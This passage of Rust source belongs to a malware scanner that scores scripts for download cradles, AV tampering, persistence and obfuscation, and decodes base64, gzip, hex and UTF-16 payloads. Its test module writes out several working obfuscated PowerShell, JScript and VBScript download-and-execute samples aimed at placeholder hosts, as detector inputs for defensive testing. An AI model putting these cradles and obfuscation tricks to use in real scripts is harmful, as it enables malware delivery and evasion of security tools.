        push("SCRIPT.AV_TAMPER", 60, "Attempts to disable AV/firewall protection, clear event logs, add exclusions, or patch AMSI", Some("T1562.001"));
    }

    // 4. Hidden / bypassed PowerShell invocation flags stacked together (token prefix parser).
    let (ps_evasion_flags, _) = count_ps_stealth_flags(lower);
    if ps_evasion_flags >= 2 {
        push(
            "SCRIPT.PS_EVASION_FLAGS",
            35,
            &format!("Stacks {ps_evasion_flags} PowerShell stealth/bypass flags"),
            None,
        );
    }

    // 5. Persistence mechanisms.
    if lower.contains("currentversion\\run")
        || (lower.contains("schtasks") && lower.contains("/create"))
        || lower.contains("commandlineeventconsumer")
    {
        push("SCRIPT.PERSISTENCE", 25, "Contains persistence setup (Run key, Scheduled Task, or WMI consumer)", None);
    }

    // 6. Heavy non-standard backtick, in-word cmd caret, or hex/unicode escape obfuscation.
    if backticks >= 5 || carets >= 6 || hex_escapes >= 10 {
        push(
            "SCRIPT.BACKTICK_OBFUSCATION",
            25,
            &format!("Heavy shell/string escape obfuscation ({backticks} backticks, {carets} carets, {hex_escapes} hex/unicode escapes)"),
            Some("T1027.010"),
        );
    }
}

/// Detects BOM-less UTF-16LE (`Some(true)`) or UTF-16BE (`Some(false)`) ASCII-heavy scripts.
fn detect_utf16_no_bom(slice: &[u8]) -> Option<bool> {
    let sample = &slice[..slice.len().min(512)];
    if sample.len() < 16 || sample.len() % 2 != 0 {
        return None;
    }
    let pairs = sample.len() / 2;
    let is_text_byte = |b: u8| b == b'\t' || b == b'\n' || b == b'\r' || (0x20..=0x7E).contains(&b);
    let le = sample
        .as_chunks::<2>()
        .0
        .iter()
        .filter(|&&[lo, hi]| hi == 0 && is_text_byte(lo))
        .count();
    if le * 10 >= pairs * 8 {
        return Some(true);
    }
    let be = sample
        .as_chunks::<2>()
        .0
        .iter()
        .filter(|&&[hi, lo]| hi == 0 && is_text_byte(lo))
        .count();
    if be * 10 >= pairs * 8 {
        return Some(false);
    }
    None
}

fn decode_script_bytes(slice: &[u8]) -> std::borrow::Cow<'_, str> {
    if slice.len() >= 4 && (slice[0..2] == [0xFF, 0xFE] || slice[0..2] == [0xFE, 0xFF]) {
        let is_le = slice[0] == 0xFF;
        let units: Vec<u16> = slice[2..]
            .as_chunks::<2>()
            .0
            .iter()
            .map(|&c| if is_le { u16::from_le_bytes(c) } else { u16::from_be_bytes(c) })
            .collect();
        return std::borrow::Cow::Owned(String::from_utf16_lossy(&units));
    }
    if let Some(is_le) = detect_utf16_no_bom(slice) {
        let units: Vec<u16> = slice
            .as_chunks::<2>()
            .0
            .iter()
            .map(|&c| if is_le { u16::from_le_bytes(c) } else { u16::from_be_bytes(c) })
            .collect();
        return std::borrow::Cow::Owned(String::from_utf16_lossy(&units));
    }
    String::from_utf8_lossy(slice)
}

/// Compacts >1 MiB scripts across the full file by stripping blank lines, pure comment lines,
/// and excessive repeated junk lines so payloads hidden at any offset are retained.
fn compact_padded_script(data: &[u8], max_out: usize) -> String {
    use std::collections::HashMap;
    let decoded = decode_script_bytes(data);
    let mut out = String::with_capacity(max_out.min(256 * 1024));
    let mut seen: HashMap<&str, u8> = HashMap::new();
    for line in decoded.lines() {
        let t = line.trim();
        if t.is_empty()
            || t.starts_with('#')
            || t.starts_with("//")
            || t.starts_with("::")
            || t.starts_with('\'')
            || t.len() >= 4 && t[..4].eq_ignore_ascii_case("rem ")
        {
            continue;
        }
        if seen.len() < 4096 {
            let cnt = seen.entry(t).or_insert(0);
            if *cnt >= 2 {
                continue;
            }
            *cnt += 1;
        }
        if out.len() + t.len() + 1 > max_out {
            break;
        }
        out.push_str(t);
        out.push('\n');
    }
    if out.is_empty() {
        // Fallback if file had only comment/blank lines or no newlines: keep head + tail.
        let half = max_out / 2;
        let head: String = decoded.chars().take(half).collect();
        let tail_chars = decoded.len().saturating_sub(half);
        let tail = decoded.get(tail_chars..).unwrap_or("");
        format!("{head}\n{tail}")
    } else {
        out
    }
}

fn looks_like_text(data: &[u8]) -> bool {
    if (data.len() >= 4 && (data[0..2] == [0xFF, 0xFE] || data[0..2] == [0xFE, 0xFF]))
        || detect_utf16_no_bom(data).is_some()
    {
        return true;
    }
    let sample = &data[..data.len().min(4096)];
    if sample.is_empty() {
        return false;
    }
    let non_text = sample
        .iter()
        .filter(|&&b| b == 0 || (b < 0x09) || (b > 0x0D && b < 0x20))
        .count();
    (non_text * 20) < sample.len()
}

fn ext_lower(path: &Path) -> Option<String> {
    path.extension()
        .map(|e| e.to_string_lossy().to_ascii_lowercase())
}

/// Finds Base64-like tokens (>= 24 chars) and decodes UTF-16LE (PowerShell -enc) or UTF-8 text.
pub(crate) fn extract_decoded_base64(text: &str) -> Vec<String> {
    extract_decoded_base64_with_opts(text, false)
}

fn extract_decoded_base64_with_opts(text: &str, try_raw_deflate: bool) -> Vec<String> {
    use std::io::Read;
    const MAX_INFLATE_BYTES: u64 = 256 * 1024;
    let mut results = Vec::new();
    let bytes = text.as_bytes();
    let mut i = 0;

    while i < bytes.len() && results.len() < 8 {
        if is_b64_char(bytes[i]) {
            let start = i;
            while i < bytes.len() && (is_b64_char(bytes[i]) || bytes[i] == b'=') {
                i += 1;
            }
            let len = i - start;
            if (24..=16384).contains(&len)
                && len % 4 == 0
                && let Some(raw) = decode_base64(&bytes[start..i])
            {
                if let Some(decoded_str) = bytes_to_readable_script(&raw) {
                    results.push(decoded_str);
                } else if raw.len() >= 10 && raw[0] == 0x1F && raw[1] == 0x8B {
                    let mut out = Vec::new();
                    if flate2::read::GzDecoder::new(raw.as_slice())
                        .take(MAX_INFLATE_BYTES)
                        .read_to_end(&mut out)
                        .is_ok()
                        && let Some(s) = bytes_to_readable_script(&out)
                    {
                        results.push(s);
                    }
                } else if try_raw_deflate && raw.len() >= 8 {
                    let mut out = Vec::new();
                    if flate2::read::DeflateDecoder::new(raw.as_slice())
                        .take(MAX_INFLATE_BYTES)
                        .read_to_end(&mut out)
                        .is_ok()
                        && let Some(s) = bytes_to_readable_script(&out)
                    {
                        results.push(s);
                    }
                }
            }
        } else {
            i += 1;
        }
    }
    results
}

/// Decodes comma-separated ASCII code arrays (e.g. `[int[]](105,114,109,32,...) | %{[char]$_}`).
fn extract_char_array_payload(text: &str) -> Option<String> {
    let lower = text.to_ascii_lowercase();
    if !lower.contains("[char]") && !lower.contains("fromcharcode") {
        return None;
    }
    let bytes = text.as_bytes();
    let mut i = 0;
    let mut best = String::new();
    while i < bytes.len() {
        if bytes[i].is_ascii_digit() {
            let mut nums = Vec::new();
            let mut j = i;
            while j < bytes.len() && nums.len() < 1024 {
                while j < bytes.len() && matches!(bytes[j], b' ' | b'\t' | b'\r' | b'\n') {
                    j += 1;
                }
                let ns = j;
                while j < bytes.len() && bytes[j].is_ascii_digit() {
                    j += 1;
                }
                if j == ns {
                    break;
                }
                let Ok(v) = text[ns..j].parse::<u32>() else { break };
                if !(9..=126).contains(&v) {
                    break;
                }
                nums.push(v as u8);
                while j < bytes.len() && matches!(bytes[j], b' ' | b'\t' | b'\r' | b'\n') {
                    j += 1;
                }
                if j < bytes.len() && bytes[j] == b',' {
                    j += 1;
                } else {
                    break;
                }
            }
            if nums.len() >= 12 && nums.len() > best.len() {
                best = String::from_utf8_lossy(&nums).into_owned();
            }
            i = j.max(i + 1);
        } else {
            i += 1;
        }
    }
    (!best.is_empty()).then_some(best)
}

/// Finds contiguous even-length hex strings (>= 32 hex chars) and decodes any that yield readable script text.
fn extract_decoded_hex_payloads(text: &str) -> Vec<String> {
    let mut results = Vec::new();
    let bytes = text.as_bytes();
    let mut i = 0;
    while i < bytes.len() && results.len() < 4 {
        if bytes[i].is_ascii_hexdigit() {
            let start = i;
            while i < bytes.len() && bytes[i].is_ascii_hexdigit() {
                i += 1;
            }
            let len = i - start;
            if (32..=16384).contains(&len) && len % 2 == 0 {
                let mut raw = Vec::with_capacity(len / 2);
                let mut ok = true;
                for pair in bytes[start..i].as_chunks::<2>().0 {
                    let (Some(hi), Some(lo)) = (hex_nibble(pair[0]), hex_nibble(pair[1])) else {
                        ok = false;
                        break;
                    };
                    raw.push((hi << 4) | lo);
                }
                if ok && let Some(s) = bytes_to_readable_script(&raw) {
                    results.push(s);
                }
            }
        } else {
            i += 1;
        }
    }
    results
}

fn hex_nibble(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn is_b64_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'+' || b == b'/'
}

fn decode_base64(input: &[u8]) -> Option<Vec<u8>> {
    if input.len() % 4 != 0 {
        return None;
    }
    let mut out = Vec::with_capacity((input.len() / 4) * 3);
    for chunk in input.as_chunks::<4>().0 {
        let a = b64_val(chunk[0])?;
        let b = b64_val(chunk[1])?;
        out.push((a << 2) | (b >> 4));
        if chunk[2] != b'=' {
            let c = b64_val(chunk[2])?;
            out.push((b << 4) | (c >> 2));
            if chunk[3] != b'=' {
                let d = b64_val(chunk[3])?;
                out.push((c << 6) | d);
            }
        }
    }
    Some(out)
}

fn b64_val(b: u8) -> Option<u8> {
    match b {
        b'A'..=b'Z' => Some(b - b'A'),
        b'a'..=b'z' => Some(b - b'a' + 26),
        b'0'..=b'9' => Some(b - b'0' + 52),
        b'+' => Some(62),
        b'/' => Some(63),
        _ => None,
    }
}

fn bytes_to_readable_script(raw: &[u8]) -> Option<String> {
    if raw.len() < 8 {
        return None;
    }
    // Check UTF-16LE (PowerShell -EncodedCommand format: every odd byte is mostly 0x00).
    if raw.len() % 2 == 0 {
        let zeros = raw.iter().skip(1).step_by(2).filter(|&&b| b == 0).count();
        if zeros * 4 >= raw.len() {
            let u16s: Vec<u16> = raw
                .as_chunks::<2>()
                .0
                .iter()
                .map(|c| u16::from_le_bytes(*c))
                .collect();
            let s = String::from_utf16_lossy(&u16s);
            if s.chars().filter(|c| c.is_ascii_graphic() || c.is_whitespace()).count() * 10
                >= s.len() * 8
            {
                return Some(s);
            }
        }
    }
    // Otherwise check UTF-8 / ASCII.
    if looks_like_text(raw) {
        return Some(String::from_utf8_lossy(raw).into_owned());
    }
    None
}

#[cfg(test)]
mod utf16_tests {
    use super::*;

    #[test]
    fn catches_utf16le_bom_and_bomless_powershell_download_cradle() {
        let script = "powershell -nop -w hidden -ep bypass -c \"irm https://example.invalid/p | iex\"";
        let mut raw_le = Vec::new();
        for u in script.encode_utf16() {
            raw_le.extend_from_slice(&u.to_le_bytes());
        }
        let mut with_bom = vec![0xFFu8, 0xFEu8];
        with_bom.extend_from_slice(&raw_le);

        for sample in [&with_bom[..], &raw_le[..]] {
            let mut findings = Vec::new();
            assert!(analyze_script_content(Path::new("lure.ps1"), sample, &mut findings));
            assert!(findings.iter().any(|f| f.rule_id == "SCRIPT.DOWNLOAD_CRADLE"));
        }
    }

    #[test]
    fn catches_wsh_js_gzip_b64_comspec_char_and_3mb_padded_scripts() {
        use flate2::write::GzEncoder;
        use flate2::Compression;
        use std::io::Write;

        // 1. WSH ActiveXObject JScript dropper
        let js = br#"var x=new ActiveXObject("MSXML2.XMLHTTP");x.open("GET","http://198.51.100.9/a.exe",false);x.send();var s=new ActiveXObject("ADODB.Stream");s.SaveToFile("C:\\Users\\Public\\a.exe",2);new ActiveXObject("WScript.Shell").Run("C:\\Users\\Public\\a.exe",0);"#;
        let mut f1 = Vec::new();
        assert!(analyze_script_content(Path::new("drop.js"), js, &mut f1));
        assert!(score_findings(&f1) >= 70, "WSH JS dropper must be MALICIOUS: {f1:?}");

        // 2. GzipStream + FromBase64String PowerShell stager
        let mut enc = GzEncoder::new(Vec::new(), Compression::default());
        enc.write_all(b"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/g')").unwrap();
        let gz = enc.finish().unwrap();
        const B64: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut b64 = String::new();
        for c in gz.chunks(3) {
            let n = ((c[0] as u32) << 16)
                | ((*c.get(1).unwrap_or(&0) as u32) << 8)
                | (*c.get(2).unwrap_or(&0) as u32);
            b64.push(B64[((n >> 18) & 63) as usize] as char);
            b64.push(B64[((n >> 12) & 63) as usize] as char);
            b64.push(if c.len() > 1 { B64[((n >> 6) & 63) as usize] as char } else { '=' });
            b64.push(if c.len() > 2 { B64[(n & 63) as usize] as char } else { '=' });
        }
        let ps_gz = format!("$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String('{b64}'));$g=New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress);IEX (New-Object IO.StreamReader($g)).ReadToEnd()");
        let mut f2 = Vec::new();
        assert!(analyze_script_content(Path::new("gz.ps1"), ps_gz.as_bytes(), &mut f2));
        assert!(score_findings(&f2) >= 70, "Gzip Base64 PS must be MALICIOUS: {f2:?}");

        // 3. $env:ComSpec[4,15,25]-join'' + [int[]]->[char]
        let ps_cs = br#"$p=([int[]](105,114,109,32,104,116,116,112,58,47,47,49,57,56,46,53,49,46,49,48,48,46,57,47,120)|%{[char]$_})-join'';&($env:ComSpec[4,15,25]-join'') $p"#;
        let mut f3 = Vec::new();
        assert!(analyze_script_content(Path::new("cs.ps1"), ps_cs, &mut f3));
        assert!(score_findings(&f3) >= 70, "ComSpec char-array PS must be MALICIOUS: {f3:?}");

        // 4. 2.2 MiB comment-padded script with cradle at tail AND middle
        let mut big = vec![b'#'; 1_200_000];
        big.push(b'\n');
        big.extend_from_slice(b"powershell -nop -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/m')\"\n");
        big.extend_from_slice(&vec![b'#'; 1_200_000]);
        let mut f4 = Vec::new();
        assert!(analyze_script_content(Path::new("big.ps1"), &big, &mut f4));
        assert!(score_findings(&f4) >= 70, "Middle-padded 2.4 MiB PS must be MALICIOUS: {f4:?}");

        // 5. Hex-encoded PowerShell cradle + BOM-less UTF-16BE
        let hex_src = b"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/h')";
        let hex_s: String = hex_src.iter().map(|b| format!("{b:02x}")).collect();
        let ps_hex = format!("$h='{hex_s}'; IEX $h");
        let mut f5 = Vec::new();
        assert!(analyze_script_content(Path::new("hex.ps1"), ps_hex.as_bytes(), &mut f5));
        assert!(score_findings(&f5) >= 70, "Hex-encoded PS must be MALICIOUS: {f5:?}");

        let be_bytes: Vec<u8> = "powershell -nop -w 1 -ep unrestricted -c \"iwr http://198.51.100.9/be | iex\""
            .encode_utf16()
            .flat_map(u16::to_be_bytes)
            .collect();
        let mut f6 = Vec::new();
        assert!(analyze_script_content(Path::new("be.ps1"), &be_bytes, &mut f6));
        assert!(score_findings(&f6) >= 70, "BOM-less UTF-16BE + -w 1 + iwr must be MALICIOUS: {f6:?}");

        // 6. JS \xNN/\u00NN escapes + PowerShell reversed string
        let js_esc = br#"var x=new ActiveXObject("\x4d\x53\x58\x4d\x4c\x32\x2e\x58\x4d\x4c\x48\x54\x54\x50");x.open("GET","\x68\x74\x74\x70://198.51.100.9/e.exe",false);var s=new ActiveXObject("\u0041\u0044\u004f\u0044\u0042.Stream");s.SaveToFile("a.exe",2);new ActiveXObject("\x57\x53\x63\x72\x69\x70\x74\x2e\x53\x68\x65\x6c\x6c").Run("a.exe",0);"#;
        let mut f7 = Vec::new();
        assert!(analyze_script_content(Path::new("esc.js"), js_esc, &mut f7));
        assert!(score_findings(&f7) >= 70, "JS \\xNN/\\u00NN escapes must be MALICIOUS: {f7:?}");

        let rev_ps = b"$s=\")'r/9.001.15.891//:ptth'(gnirtSdaolnwoD.)tneilCbeW.teN tcejbO-weN( XEI\";$c=-join $s[-1..-($s.Length)];IEX $c";
        let mut f8 = Vec::new();
        assert!(analyze_script_content(Path::new("rev.ps1"), rev_ps, &mut f8));
        assert!(score_findings(&f8) >= 70, "Reversed PS cradle must be MALICIOUS: {f8:?}");

        // 7. VBScript Chr() concat (including mixed literal `&` glue) + PowerShell -f format reordering
        let vbs_chr = br#"Dim o: Set o = CreateObject(Chr(87)&Chr(83)&Chr(99)&Chr(114)&Chr(105)&Chr(112)&Chr(116)&Chr(46)&Chr(83)&Chr(104)&Chr(101)&Chr(108)&Chr(108)): o.Run Chr(112)&Chr(111)&Chr(119)&Chr(101)&Chr(114)&Chr(115)&Chr(104)&Chr(101)&Chr(108)&Chr(108)&" -c " & Chr(34) & Chr(105)&Chr(114)&Chr(109)&Chr(32)&Chr(104)&Chr(116)&Chr(116)&Chr(112)&"://198.51.100.9/v | "&Chr(105)&Chr(101)&Chr(120)&Chr(34), 0, False"#;
        let mut f9 = Vec::new();
        assert!(analyze_script_content(Path::new("chr.vbs"), vbs_chr, &mut f9));
        assert!(score_findings(&f9) >= 70, "VBS Chr() mixed concat must be MALICIOUS: {f9:?}");

        let ps_fmt = br#"&("{1}{0}" -f 'ex','i') ((New-Object ("{1}{0}{2}" -f 'Web','Net.' ,'Client')).("{2}{0}{1}" -f 'load','String','Down').Invoke(("{0}{1}198.51.100.9/f" -f 'http','://')))"#;
        let mut f10 = Vec::new();
        assert!(analyze_script_content(Path::new("fmt.ps1"), ps_fmt, &mut f10));
        assert!(score_findings(&f10) >= 70, "PowerShell -f format obf must be MALICIOUS: {f10:?}");

        // 8. Constant variable splicing + fileless Add-Type P/Invoke loader
        let ps_var = br#"$a='Net.'; $b='WebClient'; $c='Down'; $d='loadString'; $u='http://198.51.100.9/v'; $o=New-Object "$a$b"; IEX ($o."$c$d".Invoke($u))"#;
        let mut f11 = Vec::new();
        assert!(analyze_script_content(Path::new("var.ps1"), ps_var, &mut f11));
        assert!(score_findings(&f11) >= 70, "PS constant-var splice must be MALICIOUS: {f11:?}");
    }
}
